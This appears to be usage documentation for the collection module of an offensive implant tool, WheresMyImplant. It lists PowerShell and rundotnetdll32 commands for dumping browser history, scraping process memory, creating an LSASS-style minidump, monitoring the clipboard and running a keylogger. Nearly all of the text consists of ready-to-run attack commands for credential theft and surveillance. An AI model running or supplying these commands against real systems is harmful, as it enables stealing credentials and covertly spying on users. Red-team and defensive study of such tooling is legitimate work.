## Browser History
#### Overview<br>
Reads the bookmarks, favorites, and history from Internet Explorer/Edge, Firefox, and Chrome;<br>
#### PowerShell<br>
`[WheresMyImplant.Collection]::DumpBrowserHistory()`<br>
#### rundotnetdll32 <br>
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Collection,DumpBrowserHistory`<br>

## Memory Scraper
#### Overview<br>
Reads the memory of a process and looks for interesting data.<br>
#### PowerShell<br>
`[WheresMyImplant.Collection]::ReadProcessMemory("495")`<br>
#### rundotnetdll32 <br>
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Collection,ReadProcessMemory "495"`<br>

## Memory Dump
#### Overview<br>
Creates a minidump of a processes memory.<br>
#### PowerShell<br>
`[WheresMyImplant.Collection]::MiniDump("495", "lsass.dmp")`<br>
#### rundotnetdll32 <br>
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Collection,MiniDump "495","lsass.dmp"`<br>

## Clipboard
#### Overview<br>
Monitors the clipboard for copied data.<br>
#### PowerShell<br>
`[WheresMyImplant.Collection]::Clipboard()`<br>
#### rundotnetdll32 <br>
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Collection,Clipboard`<br>

## Keylogger
#### Overview<br>
Monitors the for key presses.<br>
#### PowerShell<br>
`[WheresMyImplant.Collection]::Keylogger()`<br>
#### rundotnetdll32 <br>
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Collection,Keylogger`<br>